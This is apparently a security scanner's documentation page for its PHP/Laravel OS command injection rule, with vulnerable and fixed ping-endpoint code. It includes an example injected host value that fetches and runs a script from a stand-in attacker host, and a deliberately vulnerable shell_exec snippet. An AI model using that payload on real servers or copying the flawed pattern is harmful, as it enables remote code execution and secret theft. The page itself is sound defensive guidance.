# OS command injection

<!-- meta:start -->

| Rule id             | Severity | Confidence | CWE                                                                                                                                                 | OWASP Top 10:2025                                                      |
| ------------------- | -------- | ---------- | --------------------------------------------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------- |
| `command-injection` | Critical | High       | [CWE-78](https://cwe.mitre.org/data/definitions/78.html) Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection') | [A05:2025 Injection](https://top10.owasp.org/2025/A05_2025-Injection/) |

User input is part of a shell command run by exec(), shell_exec(), system(), passthru(), proc_open(), backticks or Process with a command string, so an attacker can run their own commands on the server.

**Fix in one line:** Pass the command as an array, Process::run(["convert", $path, $target]), so no shell parses it. If a shell string is unavoidable, wrap every value in escapeshellarg().

<!-- meta:end -->

## What it finds

Calls that hand a string to the shell: `exec()`, `shell_exec()`, `system()`, `passthru()`, `popen()`, `proc_open()`, backticks, Symfony's `Process::fromShellCommandline()` and Laravel's `Process::run()` with a string. The rule reports them when request input is part of that string.

## Why it matters

The shell treats `;`, `|`, `&&`, `$( )` and backticks as syntax. A host name of `example.com; curl evil.test/x | sh` turns a ping tool into remote code execution with the rights of the web server user, which usually means every secret in `.env`.

## Vulnerable code

```php
public function ping(Request $request)
{
    $output = shell_exec('ping -c 1 '.$request->input('host'));

    return response()->json(['output' => $output]);
}
```

## Fixed code

```php
use Illuminate\Support\Facades\Process;

public function ping(PingRequest $request) // validates host with 'required|ipv4' or a hostname regex
{
    $result = Process::run(['ping', '-c', '1', $request->validated('host')]);

    return response()->json(['output' => $result->output()]);
}
```

An argument array never goes through a shell, so there is nothing to inject into. If a shell string is unavoidable, wrap every value in `escapeshellarg()`.

## How the scanner decides

- **High confidence:** request input is traced into the command string.
- **Low confidence:** the command string is built from variables the scanner cannot trace and none of them is wrapped in `escapeshellarg()`. Artisan commands, migrations and scripts in the project root are skipped for this guess, since their input comes from the operator.

Commands passed as arrays and values wrapped in `escapeshellarg()` or `escapeshellcmd()` are not reported.

## Ignoring a finding

```php
// security-ignore command-injection -- $binary is read from config, never from a request
exec($binary.' --version');
```

## References

- [Laravel docs: processes](https://laravel.com/docs/processes)
- [OWASP OS Command Injection Defense Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html)
- [PHP manual: escapeshellarg](https://www.php.net/manual/en/function.escapeshellarg.php)
